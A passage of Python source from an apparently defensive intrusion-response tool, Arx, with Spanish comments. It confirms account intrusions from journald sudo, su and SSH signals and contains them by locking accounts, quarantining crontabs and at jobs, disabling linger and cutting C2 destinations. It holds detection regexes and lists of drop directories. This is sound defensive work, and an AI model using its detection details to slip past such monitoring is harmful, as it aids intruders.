                      "root; renamed or with that name removed where needed; their hash is kept and arx restore gives "
                      "them back): {paths}", n=len(neutralized),
                      paths=", ".join(neutralized[:6]) + (" …" if len(neutralized) > 6 else "")))
    if failed:
        out.append(tr("{n} file(s) it left could NOT be removed nor neutralized (they changed, or are root's with other "
                      "names): {paths}", n=len(failed), paths=", ".join(failed[:6]) + (" …" if len(failed) > 6 else "")))
        response.record({"kind": "evidence_hash_only", "sev": "high", "detail": tr("files left by {user}", user=user),
                         "result": failed[:50]})
    return out


_CRON_SPOOLS = ("/var/spool/cron/crontabs", "/var/spool/cron")
_AT_SPOOLS = ("/var/spool/cron/atjobs", "/var/spool/at")
LINGER_DIR = "/var/lib/systemd/linger"


def _drop_jobs(user: str) -> list[str]:
    """Su crontab y sus trabajos at, a la cuarentena; su linger (servicios de usuario que siguen sin sesión), fuera."""
    import stat as _stat

    from arx.modules import response
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    out = []
    for spool in _CRON_SPOOLS:
        path = os.path.join(spool, user)
        try:
            st = os.lstat(path)
        except OSError:
            continue
        q = response.quarantine_file(path, persistence=True, kind="intrusion") if _stat.S_ISREG(st.st_mode) else None
        if q and getattr(q, "how", "moved") != "copy":
            out.append(tr("its crontab ({p}) moved to quarantine", p=path) if getattr(q, "how", "moved") == "moved"
                       else response.kept_text(q, path))
    for spool in _AT_SPOOLS:
        try:
            names = os.listdir(spool)
        except OSError:
            continue
        n = 0
        for name in names[:500]:
            path = os.path.join(spool, name)
            try:
                st = os.lstat(path)
            except OSError:
                continue
            if _stat.S_ISREG(st.st_mode) and st.st_uid == uid and not name.startswith(".") \
                    and (q := response.quarantine_file(path, persistence=True, kind="intrusion")) \
                    and getattr(q, "how", "moved") in ("moved", "neutralized", "renamed"):
                n += 1
        if n:
            out.append(tr("{n} at job(s) moved to quarantine", n=n))
    if os.path.exists(os.path.join(LINGER_DIR, user)):
        from arx import sdbus
        try:
            import subprocess
            if sdbus.sysinit_active() is False:
                # tras un apagado cancelado tarde: loginctl arrancaría logind por D-Bus y, con él, sysinit.target;
                # quitar su marca de linger es lo que hace loginctl, y logind lo lee al arrancar
                os.unlink(os.path.join(LINGER_DIR, user))
                out.append(tr("its user services no longer run without a session (linger off)"))
            elif runcmd.run(["loginctl", "disable-linger", user], capture_output=True, timeout=15).returncode == 0:
                out.append(tr("its user services no longer run without a session (linger off)"))
        except (OSError, subprocess.SubprocessError):
            pass
    return out


def _can_log_in(user: str, ips=None) -> bool:
    """¿Es una puerta? Con shell de entrada y con contraseña o llaves, también una cuenta de sistema (en pruebas:
    `backup`, uid 34, con /bin/bash y la contraseña que el bot adivinó desde dentro, quedó abierta tras la contención)."""
    from arx.modules import doors, response
    try:
        p = pwd.getpwnam(user)
    except KeyError:
        return False
    if p.pw_uid == 0 or not response._login_shell(user):
        return False
    # rc4 (puertas): la misma verdad que la guarda de no dejar fuera, leída al revés: lo seguro y lo dudoso son puerta
    return doors.can_get_in(user, origins=ips)   # from where the intruder came: the sshd of those addresses


def contain(user: str, actor: dict, cfg: dict | None, enforce: bool) -> dict:
    """Todo lo que se hace ante una intrusión confirmada de `user`. Devuelve el informe."""
    from arx.modules import response
    priv = privilege(user)
    rep = {"user": user, "privilege": priv, "classes": sorted({s["cls"] for s in actor["signals"]}),
           "signals": [s["detail"] for s in actor["signals"]][:12], "ips": actor.get("ips") or [], "done": [],
           "enforce": enforce, "story": story_lines(user, actor, priv), "score": score(actor["signals"])[0],
           "fps": [sig.get("fp") for sig in actor["signals"] if sig.get("fp")]}
    _mark_incident(rep["fps"], "intrusion")   # H5: nada de esta intrusión se propone nunca como «normal»
    if not enforce:
        rep["done"].append(tr("observe mode: with --enforce the account would have been locked, its processes ended "
                              "and its persistence removed"))
        rep["summary"] = _summary(rep)
        return rep
    rep["evidence"] = _evidence([s for s in actor["signals"] if s["cls"] in (EXEC, IMPACT)
                                 or s.get("kind") in ("uid_elevation", "gid_elevation")], user)
    if rep["evidence"]:
        rep["done"].append(tr("programs kept as evidence: {q}", q=", ".join(rep["evidence"])))
    # la cuenta: si puede entrar al sistema y no es la última de administración
    if _can_log_in(user, actor.get("ips")) and priv != "root":
        ip = (actor.get("ips") or [""])[0]
        ats = sorted(str(s.get("at")) for s in actor["signals"] if s.get("at"))
        f = {"kind": "login_users", "sev": "crit", "detail": tr("intrusion confirmed on account {user}", user=user),
             "target": {"user": f"{user}@{ip}" if ip else user}, "fp_key": f"intrusion|{user}",
             **({"since": ats[0]} if ats else {})}   # rc4 (puertas): el comienzo, para «lo de antes del incidente»
        ident = response.contain_identity(f, tr("Arx, on its own: intrusion confirmed by deterministic signals"),
                                          cfg=cfg, indefinite_origin=True)
        rep["done"].append(ident.get("summary") or "")
        rep["locked"] = bool(ident.get("locked"))
        for other in (actor.get("ips") or [])[1:]:
            b = response._block_origin(other, user, cfg, indefinite=True)
            if b:
                rep["done"].append(b)
    # sus procesos implicados: los de una cuenta de servicio (bloquearla tumbaría el servicio), y los que aún vivan de
    # una cuenta ya bloqueada (lo lanzado como root desde su sesión no lo cierra el bloqueo de la cuenta)
    for s in actor["signals"]:
        # 0.1.2 (idea B): el proceso que se hizo root sin razón también (lo dejó congelado privwatch o el gate)
        if s["cls"] in (EXEC, IMPACT) or s.get("kind") in ("uid_elevation", "gid_elevation"):
            done = _end(s.get("finding") or {}, user)
            if done:
                rep["done"].append(done)
    # su C2: los destinos a los que habló la cuenta en su ventana (señuelo, 9-dic: el cron del bot llamaba a su
    # servidor cada 30 min y nada lo cortaba). Lo que también usan otras cuentas (un espejo, un DNS) no se toca
    rep["done"] += _cut_c2(user, actor, _artifact_c2(user))
    # todo lo que dejó: sus ejecutables en los sitios compartidos (aunque no se hayan visto correr), y su crontab, sus
    # trabajos at y su linger aunque no haya un hallazgo propio de ellos
    ran = {str(((s.get("finding") or {}).get("target") or {}).get("exe") or "") for s in actor.get("signals") or []}
    rep["done"] += _sweep_drops(user, ran) + _drop_jobs(user)
    # la persistencia: lo plantado a la cuarentena, lo cambiado de vuelta desde la bóveda
    for s in actor["signals"]:
        fi = s.get("finding") or {}
        if s["cls"] in (PERSIST, PRIVESC) and fi.get("kind") == "integrity" and (fi.get("target") or {}).get("path"):
            rep["done"].append(response._execute_tier2(fi))
        elif fi.get("kind") in ("suid_new", "sgid_new", "file_caps_new") and (fi.get("target") or {}).get("path"):
            rep["done"].append(response._execute_tier2(fi))
    # lo que esperaba la palabra de alguien por este actor ya está decidido
    fps = [s["fp"] for s in actor["signals"] if s.get("fp")]   # 02-H9: por la huella completa, no por su prefijo
    with config.locked():   # 03-H7: leer y escribir dentro (un pendiente añadido a la vez por otro se perdía)
        pend = [p for p in response._load_pending() if not any(response.pending_is(p, f) for f in fps)]
        response._save_pending(pend)
    rep["summary"] = _summary(rep)
    response.record({"kind": "incident", "finding_kind": "intrusion", "sev": "crit", "tier": 2,
                     "detail": tr("intrusion confirmed on account {user}: {classes}", user=user,
                                  classes=classes_text(rep["classes"])),
                     "status": rep["summary"], "target": {"user": user, "ips": rep["ips"]},
                     "why": tr("an account that gets in, runs hidden or obfuscated programs, plants persistence or "
                               "reaches for privileges is not a user having a bad day"),
                     "new": True, "fp": f"intrusion:{user}", "graph": graph(user, actor),
                     "story": rep["story"], "fps": rep["fps"][:MAX_SIGNALS]})
    # rc11: su origen y su C2, candidatos a la red de Arx (si este host participa). Solo se apunta: la IA de este host
    # y el envío van en el hilo de la red, nunca aquí.
    try:
        from arx.modules import peers
        for b in response._load_blocks():
            if b.get("group") == f"intrusion:{user}":
                peers.consider(b, "ai")
    except Exception:  # noqa: BLE001 - la red nunca frena una contención
        pass
    return rep


def _net24(ip: str) -> str | None:
    import ipaddress
    try:
        a = ipaddress.ip_address(str(ip))
    except ValueError:
        return None
    return str(ipaddress.ip_network(f"{a}/{24 if a.version == 4 else 64}", strict=False)) if a.is_global else None


def siblings(user: str, actor: dict, d: dict) -> list[str]:
    """Las otras cuentas que entraron con contraseña desde el origen de una intrusión ya confirmada (la misma IP
    pública; o su red /24 si además la contraseña se adivinó tras una ráfaga), en la ventana y sin contener aún. Una
    /24 sola no basta: la comparten un operador móvil, una nube o una oficina. En pruebas, el bot entró como `test`
    desde una IP y el mismo operador, horas después, como `backup` desde otra de su /24: contener solo `test` dejó
    `backup` abierta con una contraseña que el atacante conoce. Root no: de root nunca hay contención automática."""
    # solo direcciones públicas: la del propio servidor o una de la red local la comparten todas sus cuentas (quien
    # ataca desde dentro se atribuye por su proceso, no por su IP)
    ips = {str(i) for i in (actor.get("ips") or []) if i and _net24(i)}
    nets = {n for n in (_net24(i) for i in ips) if n}
    if not ips:
        return []
    out = []
    for other, o in d["actors"].items():
        if other == user or o.get("contained_at") or privilege(other) in ("root", "unknown", "admin"):
            continue   # una cuenta de administración no se contiene por parentesco: sus propios pasos deciden
        hit = False
        for sig in o.get("signals") or []:
            if sig.get("cls") != ACCESS or int(sig.get("sev") or 0) < 3:
                continue
            ip = str(((sig.get("finding") or {}).get("target") or {}).get("ip") or "")
            if not ip:
                ip = str(((sig.get("finding") or {}).get("target") or {}).get("user") or "").partition("@")[2]
            if ip and _net24(ip) and (ip in ips or (_net24(ip) in nets and sig.get("kind") == "credential_guessed")):
                hit = True
                break
        if hit:
            out.append(other)
    return out


# ── la historia de antes de Arx (o de una versión que no la juzgaba): una vez al instalar o al actualizar ───────
RETRO_DAYS = 14
RETRO_LINES_MAX = 400_000
_SUDO_DENY = re.compile(r"^\s*([a-z_][a-z0-9_.-]{0,31}\$?) : (?:user NOT in sudoers|user NOT authorized on host|"
                        r"command not allowed) ;.*?\bCOMMAND=(\S+)")
_SU_FAIL = re.compile(r"^FAILED SU \(to (\S+)\) ([a-z_][a-z0-9_.-]{0,31}\$?) on ")
_WRITABLE = ("/tmp/", "/var/tmp/", "/dev/shm/", "/run/user/")


def _retro_path():
    return config.state_dir() / "retro.json"


def _journal_history(days: int) -> list[tuple[float, str, str]]:
    """(epoch, sshd|sudo|su, mensaje) de los últimos `days` días; [] sin journald.

    `_COMM` lo elige quien escribe (una copia de `logger` llamada sshd): solo cuenta la línea cuyo emisor de verdad
    (`_EXE`, que journald lee del núcleo) es el binario de sshd, sudo o su, como en el camino en vivo (revisión de
    seguridad de rc8: con líneas falsas, un usuario sin privilegios hacía que Arx bloqueara cuentas e IP ajenas). Sin
    poder fijar los binarios de sshd, la historia de SSH no se juzga."""
    import json as _json
    import subprocess
    from arx.modules import sensors
    sshd = sensors.sshd_exes_filter()
    try:
        r = runcmd.run(["journalctl", "--no-pager", "-q", "-o", "json", f"--since=-{int(days)}d",
                            "--output-fields=MESSAGE,_COMM,_EXE,SYSLOG_IDENTIFIER,_PID,_BOOT_ID,"
                            "_SOURCE_REALTIME_TIMESTAMP",
                            *sensors._SSHD_COMM_ALL, "+", *sensors._LOCAL_AUTH_COMM, "+", *sensors._LOCAL_AUTH_MATCH[:-1]],
                           capture_output=True, text=True, errors="replace", timeout=120)
    except (OSError, subprocess.TimeoutExpired):
        return []
    out = []
    for line in textlines(r.stdout)[-RETRO_LINES_MAX:]:
        try:
            e = _json.loads(line)
        except ValueError:
            continue
        if not isinstance(e, dict) or not sensors._name_local_auth(e):
            continue
        comm, exe = str(e.get("_COMM") or ""), sensors._exe(e)
        if comm in ("sudo", "su"):
            who = comm
        elif sshd is not None and exe in sshd:
            who = "sshd"
        else:
            continue
        msg = e.get("MESSAGE")
        if isinstance(msg, list):   # bytes en el journal
            msg = bytes(b & 0xFF for b in msg if isinstance(b, int)).decode("utf-8", "replace")
        try:
            out.append((int(e["__REALTIME_TIMESTAMP"]) / 1e6, who, str(msg or "")))
        except (KeyError, TypeError, ValueError):
            continue
    return out


def history_signals(events: list[tuple[float, str, str]], known: set, own: set) -> dict[str, dict]:
    """Las señales de intrusión que deja el registro de accesos, por cuenta: {cuenta: {"signals": […], "ips": […]}}.
    · un acceso con contraseña desde un origen que la base no conoce (alto); tras una ráfaga de fallos desde allí,
      adivinada (crítico; desde una dirección del propio servidor, inequívoca);
    · un sudo negado (fuera de sudoers): escalada; con un programa de /tmp, /var/tmp o /dev/shm, crítica;
    · un `su` fallido a root de una cuenta que no administra."""
    from arx.modules import sensors
    fails: dict[str, list[float]] = {}
    actors: dict[str, dict] = {}

    def add(user, cls, sev, kind, at, detail, target, internal=False):
        a = actors.setdefault(user, {"signals": [], "ips": []})
        fp = f"retro|{kind}|{user}|{detail}"[:200]
        if any(x["fp"] == fp for x in a["signals"]):
            return
        a["signals"].append({"cls": cls, "sev": sev, "kind": kind, "fp": fp, "retro": True,
                             "at": datetime.fromtimestamp(at, timezone.utc).isoformat(),
                             **({"internal": True} if internal else {}), "detail": detail[:240],
                             "finding": {"kind": kind, "sev": {3: "high", 4: "crit"}.get(sev, "med"),
                                         "detail": detail[:400], "target": target}})
        if target.get("ip") and target["ip"] not in a["ips"]:
            a["ips"].append(target["ip"])

    for at, comm, msg in sorted(events):
        if comm.startswith("sshd"):
            m = sensors.AUTH_TRY_RE.search(msg) or sensors.AUTH_FAIL_RE.search(msg)
            if m and msg.startswith("Failed"):
                ip = m.group(2)
                fails[ip] = [t for t in fails.get(ip, []) if at - t <= sensors.AUTH_WINDOW_S] + [at]
                continue
            acc = sensors.parse_accepted(msg)
            if not acc or acc.get("method") not in ("password", "keyboard-interactive"):
                continue
            user, ip = acc["user"], acc["origin"]
            if f"{user}@{ip}" in known:
                continue
            n = len([t for t in fails.get(ip, []) if at - t <= sensors.AUTH_WINDOW_S])
            stamp = datetime.fromtimestamp(at, timezone.utc).strftime("%Y-%m-%d %H:%M")
            if n >= sensors.GUESSED_AFTER:
                fails.pop(ip, None)
                add(user, ACCESS, 4, "credential_guessed", at,
                    tr("{stamp} UTC: {user} logged in by password from {ip} right after {n} failed attempts from there",
                       stamp=stamp, user=user, ip=ip, n=n), {"ip": ip, "user": f"{user}@{ip}"}, internal=ip in own)
            else:
                add(user, ACCESS, 3, "login_users", at,
                    tr("{stamp} UTC: {user} logged in by password from {ip}, an origin this server did not know",
                       stamp=stamp, user=user, ip=ip), {"ip": ip, "user": f"{user}@{ip}"})
        elif comm == "sudo" and (m := _SUDO_DENY.match(msg)):
            user, cmd = m.group(1), m.group(2)
            stamp = datetime.fromtimestamp(at, timezone.utc).strftime("%Y-%m-%d %H:%M")
            dropped = cmd.startswith(_WRITABLE)
            # una persona que prueba sudo sin estar en sudoers es un despiste (débil); una cuenta de servicio, o
            # un programa recién soltado en /tmp, /var/tmp o /dev/shm, es escalada
            sev = 4 if dropped else 3 if privilege(user) == "service" else 2
            add(user, PRIVESC, sev, "local_auth_failure", at,
                tr("{stamp} UTC: {user}, outside sudoers, tried sudo {cmd}", stamp=stamp, user=user, cmd=cmd[:120]),
                {"user": user, "path": cmd[:200], "denied": True})
        elif comm == "su" and (m := _SU_FAIL.match(msg)) and m.group(1) == "root":
            user = m.group(2)
            if privilege(user) in ("admin", "root"):
                continue
            stamp = datetime.fromtimestamp(at, timezone.utc).strftime("%Y-%m-%d %H:%M")
            add(user, PRIVESC, 3 if privilege(user) == "service" else 2, "local_auth_failure", at,
                tr("{stamp} UTC: {user} tried su to root and failed", stamp=stamp, user=user), {"user": user})
    return actors


def _window_confirmed(signals: list[dict], priv: str) -> list[dict] | None:
    """Las señales de la primera ventana de 24 h que confirma una intrusión, o None."""
    sigs = sorted(signals, key=lambda x: x.get("at", ""))
    for i in range(len(sigs)):
        start = datetime.fromisoformat(sigs[i]["at"])
        win = [x for x in sigs[i:] if (datetime.fromisoformat(x["at"]) - start).total_seconds() <= WINDOW_S]
        if confirmed(win, priv):
            return win
    return None


def history_intrusions(events=None, days: int = RETRO_DAYS, d: dict | None = None) -> dict[str, dict]:
    """{cuenta: actor} de las intrusiones confirmadas en el registro de accesos (y sus hermanas), sin contener nada.
    Lo usan el triaje (`arx triage`) y la contención retroactiva."""
    from arx.modules import baseline, sensors
    events = _journal_history(days) if events is None else events
    base = baseline.load() or {}
    known = set((base.get("sets") or {}).get("login_users") or [])
    actors = history_signals(events, known, sensors._own_addresses())
    d = d if d is not None else load()
    locked = _locked_accounts()
    hits: dict[str, dict] = {}
    for user, a in actors.items():
        priv = privilege(user)
        if priv in ("root", "unknown") or user in locked:
            continue
        win = _window_confirmed(a["signals"], priv)
        if win:
            hits[user] = {"signals": win, "ips": a["ips"], "retro": True}
    # hermanas de lo confirmado ahora y de lo que ya estaba contenido: su origen según la historia, el estado y
    # los bloqueos (una versión anterior no guardaba el actor contenido más allá de 24 h)
    origins = {u: list(h["ips"]) for u, h in hits.items()}
    by_block = _origins_of_locked()
    for u in locked | {x for x, a in d["actors"].items() if a.get("contained_at")}:
        ips = list((actors.get(u) or {}).get("ips") or []) + list((d["actors"].get(u) or {}).get("ips") or []) + \
            by_block.get(u, [])
        if ips:
            origins.setdefault(u, []).extend(ips)
    view = {"actors": {x: {**actors[x], "signals": [s for s in actors[x]["signals"] if s["cls"] == ACCESS]}
                       for x in actors if x not in hits and x not in locked}}
    for u, ips in origins.items():
        for other in siblings(u, {"ips": list(dict.fromkeys(ips))}, view):
            if other not in hits:
                hits[other] = {**actors[other], "retro": True, "sibling_of": u}
    return hits


def retro_hunt(cfg: dict | None = None, enforce: bool = True, days: int = RETRO_DAYS, events=None,
               force: bool = False) -> list[dict]:
    """Lo que entró ANTES de que Arx lo juzgara (al instalar, o al actualizar desde una versión que no tenía esta regla)
    pasa por la misma regla que en vivo. Servidor de pruebas, 10-dic: rc6 erradicó `test` pero no miró `backup`, cuya
    contraseña el bot adivinó dos días antes desde dentro; seguía abierta. Las cuentas con una intrusión confirmada en su
    historia, y sus hermanas (mismo origen), se contienen ahora: la cuenta, sus restos, su C2 y su origen.
    Una vez por versión (salvo `force`). Devuelve los informes de contención."""
    from arx import __version__
    # decidir bajo el cerrojo del estado (el mismo que el barrido y `arx unlock`); contener fuera (es lento, y
    # `arx unlock` no espera minutos); y volver a leer bajo el cerrojo para escribir solo lo de cada cuenta contenida
    with _lock, config.locked("intrusion"):
        st = config.read_json(_retro_path(), {}) or {}
        # repetir si cambió la versión, o si la vez anterior solo observaba y ahora protege
        if not force and st.get("version") == __version__ and (st.get("enforce") or not enforce):
            return []
        d = load()
        hits = history_intrusions(events, days, d)
        seen = {u: dict((d["actors"].get(u) or {}).get("cleared") or {}) for u in hits}
    reports = []
    now = _now()
    for user, actor in list(hits.items()):
        with _lock, config.locked("intrusion"):   # justo antes: lo que una persona desbloqueó no se bloquea ni un momento
            if _cleared_since(load()["actors"].get(user) or {}, seen.get(user) or {}, actor):
                hits.pop(user)
                continue
        rep = contain(user, actor, cfg, enforce)
        rep["retro"] = True
        if actor.get("sibling_of"):
            rep["sibling_of"] = actor["sibling_of"]
        reports.append(rep)
    with _lock, config.locked("intrusion"):
        if enforce and hits:
            d = load()
            for user, actor in hits.items():
                a = d["actors"].setdefault(user, {"signals": [], "ips": []})
                if _cleared_since(a, seen.get(user) or {}, actor):
                    continue             # una persona la desbloqueó mientras tanto: lo suyo manda
                a["contained_at"] = now.isoformat()
                a["history"] = ((a.get("history") or []) + actor["signals"])[-MAX_SIGNALS:]
                a["ips"] = list(dict.fromkeys((a.get("ips") or []) + actor["ips"]))
            config.write_json(_path(), d)
        config.write_json(_retro_path(), {"version": __version__, "at": _now().isoformat(), "days": days,
                                          "enforce": bool(enforce), "contained": sorted(hits) if enforce else []})
    announce(reports, cfg)
    return reports


def _cleared_since(a: dict, before: dict, actor: dict) -> bool:
    """¿Una persona juzgó esa cuenta después de decidir contenerla? (`arx unlock` apunta en «cleared» lo que tenía)"""
    return any(before.get(k) != v for k, v in (a.get("cleared") or {}).items())


def _locked_accounts() -> set:
    from arx.modules import response
    return {b["revert"].get("user") for b in response._load_blocks() if response._is_account_lock(b)}


def _origins_of_locked() -> dict[str, list[str]]:
    """{cuenta bloqueada por una intrusión: [sus orígenes]} según los bloqueos (versiones anteriores no guardaban el
    actor contenido en intrusions.json más allá de 24 h)."""
    from arx.modules import response
    out: dict[str, list[str]] = {}
    for b in response._load_blocks():
        rv = b.get("revert") if isinstance(b.get("revert"), dict) else {}
        if b.get("origin_of") and rv.get("ip"):
            out.setdefault(b["origin_of"], []).append(str(rv["ip"]))
    return {u: ips for u, ips in out.items() if u}


_CLASS_LABEL = {ACCESS: "access", EXEC: "execution", PERSIST: "persistence", PRIVESC: "privilege escalation",
                EVASION: "evasion", IMPACT: "impact", DISCOVERY: "discovery", AI: "AI hunt"}


def classes_text(classes) -> str:
    return ", ".join(tr(_CLASS_LABEL.get(c, c)) for c in classes)


def _summary(rep: dict) -> str:
    if not rep.get("enforce"):
        return tr("Intrusion confirmed on account {user} ({classes}). Observe mode: nothing was done.",
                  user=rep["user"], classes=classes_text(rep["classes"])) + "\n" + \
            "\n".join(f"  · {x}" for x in rep["done"] if x)
    lines = [tr("Arx contained an intrusion on account {user} on its own, without waiting: the signals were "
                "unambiguous ({classes}).", user=rep["user"], classes=classes_text(rep["classes"]))]
    lines += [f"  {x}" for x in (rep.get("story") or [])[1:9]]
    lines += [f"  · {x}" for x in rep["done"] if x]
    lines.append(tr("To undo: arx unlock {user} (the account) · arx restore (quarantined files) · arx undo (blocks).",
                    user=rep["user"]))
    return "\n".join(lines)


def step(findings: list[dict], cfg: dict | None, enforce: bool, now: datetime | None = None) -> list[dict]:
    """Desde el guardián, tras cada barrido: anota, confirma, contiene, y decide lo que lleva esperando de más."""
    with _lock, config.locked("intrusion"):   # B100: `arx unlock` (otro proceso) también escribe este estado
        return _step(findings, cfg, enforce, now)


def note_now(findings: list[dict]) -> None:
    """Desde el vigía de exec (lo congelado en caliente no sale en el barrido): solo anota; decide el barrido."""
    with _lock, config.locked("intrusion"):
        d = note(findings)
        config.write_json(_path(), d)


CLEARED_KEEP_S = 30 * 86400


def _judged_key(fp, target) -> str:
    """Una ejecución concreta: la huella y sus procesos (el mismo programa en otro proceso es otra ejecución)."""
    t = target if isinstance(target, dict) else {}
    pids = t.get("pids") if isinstance(t.get("pids"), list) else ([t["pid"]] if t.get("pid") is not None else [])
    return f"{fp}|{','.join(sorted(str(p) for p in pids))}"


def _only_judged(actor: dict) -> bool:
    """¿Son todas sus señales algo ya juzgado (contenido antes, o revisado por una persona al desbloquear)?"""
    judged, cleared = actor.get("judged") or {}, actor.get("cleared") or {}
    sigs = [sg for sg in actor.get("signals") or [] if isinstance(sg, dict)]
    return bool(sigs) and bool(judged or cleared) and all(
        sg.get("fp") in cleared or _judged_key(sg.get("fp"), (sg.get("finding") or {}).get("target")) in judged
        for sg in sigs)


def _judge(actor: dict, now: datetime) -> None:
    """Lo que se acaba de contener queda juzgado (CLEARED_KEEP_S): si el barrido lo vuelve a ver, no es prueba nueva."""
    judged = dict(actor.get("judged") or {})
    for sg in actor.get("signals") or []:
        if isinstance(sg, dict) and sg.get("fp"):
            judged[_judged_key(sg["fp"], (sg.get("finding") or {}).get("target"))] = now.isoformat()
    actor["judged"] = judged


def forget_signal(fp: str, now: datetime | None = None) -> str | None:
    """`arx accept` por una PERSONA: lo aceptado deja de ser una señal viva en la historia de la cuenta que la tiene
    (señuelo, rc14: el sudoers de la supervisión, ya aceptado, seguía en la historia de `administrador` hasta que
    caducara la ventana). Una huella viva está en las señales de UNA sola cuenta (`note` no la repite), y de ahí sale
    la cuenta: la entrada de findings no guarda a quién se atribuyó (revisión de pista D, HZ#17). Nunca se olvida en
    una cuenta contenida ni con historia confirmada (eso lo juzga la contención, no una aceptación), y el historial no
    se toca (HZ#14). Queda juzgada en esa cuenta (`cleared`); la foto de la historia se pone al día sin avisar. Nunca la
    llama la IA (HZ#15). Devuelve la cuenta que perdió el paso, para apuntarlo. Se llama FUERA del bloqueo del estado
    de response (orden: intrusión → estado)."""
    now = now or _now()
    with _lock, config.locked("intrusion"):
        d = load()
        for user, a in d["actors"].items():
            sigs = a.get("signals") or []
            if not any(isinstance(sg, dict) and sg.get("fp") == fp for sg in sigs):
                continue
            if a.get("contained_at") or confirmed(sigs, a.get("privilege") or privilege(user)):
                return None
            rest = [sg for sg in sigs if not (isinstance(sg, dict) and sg.get("fp") == fp)]
            cleared = dict(a.get("cleared") or {})
            cleared[fp] = now.isoformat()
            a.update(signals=rest, cleared=cleared)
            if a.get("story_recorded"):
                a["story_recorded"] = _stamp(rest)
            config.write_json(_path(), d)
            return user
    return None


def human_cleared(user: str, now: datetime | None = None) -> None:
    """B100: una persona desbloqueó la cuenta. Lo que la cuenta tenía como prueba (señales e historial) queda juzgado:
    no vuelve a contenerla, ni hoy ni cuando caduque la ventana. Lo nuevo (otra huella) sí cuenta. Se llama FUERA del
    bloqueo del estado de response (orden de bloqueos: intrusión → estado, como en el barrido)."""
    now = now or _now()
    riskbook.forget_subject(f"user:{user}", now=now)   # 0.1.3 (B48): nor in its story of 90 days
    with _lock, config.locked("intrusion"):
        d = load()
        a = d["actors"].get(user)
        if not a:
            return
        cleared = dict(a.get("cleared") or {})
        for sg in (a.get("signals") or []) + (a.get("history") or []):
            if isinstance(sg, dict) and sg.get("fp"):
                cleared[sg["fp"]] = now.isoformat()
        a.update(signals=[], history=[], cleared=cleared)
        a.pop("contained_at", None)
        config.write_json(_path(), d)


def _run_key(s: dict) -> tuple:
    t = (s.get("finding") or {}).get("target") or {}
    return s.get("fp"), tuple(sorted(str(p) for p in (t.get("pids") or [])))


def _step(findings: list[dict], cfg: dict | None, enforce: bool, now: datetime | None = None) -> list[dict]:
    from arx.modules import response
    now = now or _now()
    s = settings(cfg)
    d = load()
    pending = [{"kind": p.get("kind"), "sev": p.get("sev"), "detail": p.get("detail"), "target": p.get("target"),
                "fp_key": p.get("fp_key"), "_at": p.get("at")} for p in response._load_pending()]
    note(list(findings) + pending, now, d)
    reports = []
    if s["mode"] == "autonomous":
        for user, actor in list(d["actors"].items()):
            if _only_judged(actor):
                # B100 (señuelo, 11-dic): todo lo que tiene ya se contuvo (la misma ejecución) o lo revisó una persona al
                # desbloquear. El barrido lo repite mientras siga ahí; al caducar la marca de «ya contenida» (24 h)
                # volvía a contener con esa misma prueba, cada día. Basta una ejecución nueva para que vuelva a contar
                continue
            if actor.get("contained_at"):
                try:
                    since = (now - datetime.fromisoformat(actor["contained_at"])).total_seconds()
                except ValueError:
                    since = WINDOW_S
                # que corra DE NUEVO: otro proceso, u otro programa, que no estaba en la historia ya contenida (lo que no
                # se pudo terminar no hace volver a contener cada 5 min)
                done = {_run_key(s) for s in actor.get("history") or []}
                runs_again = any(s.get("cls") in (EXEC, IMPACT) and _run_key(s) not in done
                                 for s in actor.get("signals") or [])
                if since < RECONTAIN_AFTER_S or not runs_again:
                    continue
            # la historia, como un incidente que crece; solo con lo de las reglas (02-H4: acceso + cazador ya pasaba
            # de STORY_OPEN y abría una historia, que además para el aprendizaje de esa cuenta)
            if score(_deterministic(actor["signals"]))[0] >= STORY_OPEN:
                actor["privilege"] = privilege(user)
                if actor["privilege"] not in ("root", "unknown"):   # de root nunca hay contención: sus hallazgos ya avisan
                    _record_story(user, actor, actor["privilege"])
            if not confirmed(actor["signals"], "user"):
                continue    # la regla más permisiva primero: preguntar a sudoers solo si puede hacer falta
            priv = privilege(user)
            if not confirmed(actor["signals"], priv):
                continue
            if _capped(d, user):
                _over_cap(user, actor, cfg, enforce, now)
                continue
            rep = contain(user, actor, cfg, enforce)
            reports.append(rep)
            if enforce:
                actor["contained_at"] = now.isoformat()
                d["contained"].append({"at": now.isoformat(), "user": user})
                _judge(actor, now)
                # lo de esta historia pasa al historial: lo que vuelva a aparecer es una historia nueva
                actor["history"] = ((actor.get("history") or []) + actor["signals"])[-MAX_SIGNALS:]
                actor["signals"] = []
                for other in siblings(user, actor, d):
                    o = d["actors"][other]
                    if _capped(d, other):   # el freno vale también para las hermanas
                        _over_cap(other, o, cfg, enforce, now)
                        continue
                    d["contained"].append({"at": now.isoformat(), "user": other})
                    rep2 = contain(other, o, cfg, enforce)
                    rep2["sibling_of"] = user
                    reports.append(rep2)
                    o["contained_at"] = now.isoformat()
                    _judge(o, now)
                    o["history"] = ((o.get("history") or []) + o["signals"])[-MAX_SIGNALS:]
                    o["signals"] = []
        if enforce:
            reports += decide_pending(s["decide_after_s"], now)
    config.write_json(_path(), d)
    announce(reports, cfg)
    return reports


def announce(reports: list[dict], cfg: dict | None) -> None:
    """Cada contención, por los canales que haya, con sus botones (desbloquear, decidir su C2 y su origen)."""
    if not reports:
        return
    try:
        from arx import notify
        from arx.modules import actions
        if notify.channels(cfg or {}):
            for r in reports:
                buttons = actions.intrusion_offers(r["user"], r.get("summary") or "", r.get("fps")) \
                    if r.get("user") and r.get("enforce") and r.get("locked") else []
                if r.get("user") and r.get("enforce"):   # su C2 y su origen, cortados sin plazo: tú decides
                    buttons += actions.block_decision_offers(f"intrusion:{r['user']}", r.get("summary") or "")
                buttons = buttons or None
                notify.send(r.get("summary") or str(r), cfg, actions=buttons)
    except Exception:  # noqa: BLE001 - el aviso nunca tumba la defensa
        pass


# ── lo que espera de más: a los 60 s, si las señales son fuertes ─────────────
def _decidable(p: dict) -> bool:
    """¿Se ejecuta solo un pendiente al que nadie contestó? Solo con señales fuertes y nunca contra lo que pudo hacer
    quien administra: un cambio de configuración de una cuenta de administración (o sin autor) sigue esperando."""
    kind = p.get("kind")
    finding = {"kind": kind, "sev": p.get("sev"), "target": p.get("target") or {}, "detail": p.get("detail")}
    if _SEV.get(str(p.get("sev")), 0) < 3:
        return False
    user, _ips = actor_of(finding)
    priv = privilege(user) if user else "unknown"
    if kind in ("processes", "executables", "attack_tool", "cryptominer", "fileless_exec"):
        return priv in ("user", "service")     # lo de una cuenta normal o de servicio; lo de quien administra, no
    if kind == "integrity":
        group = str((p.get("target") or {}).get("file") or "")
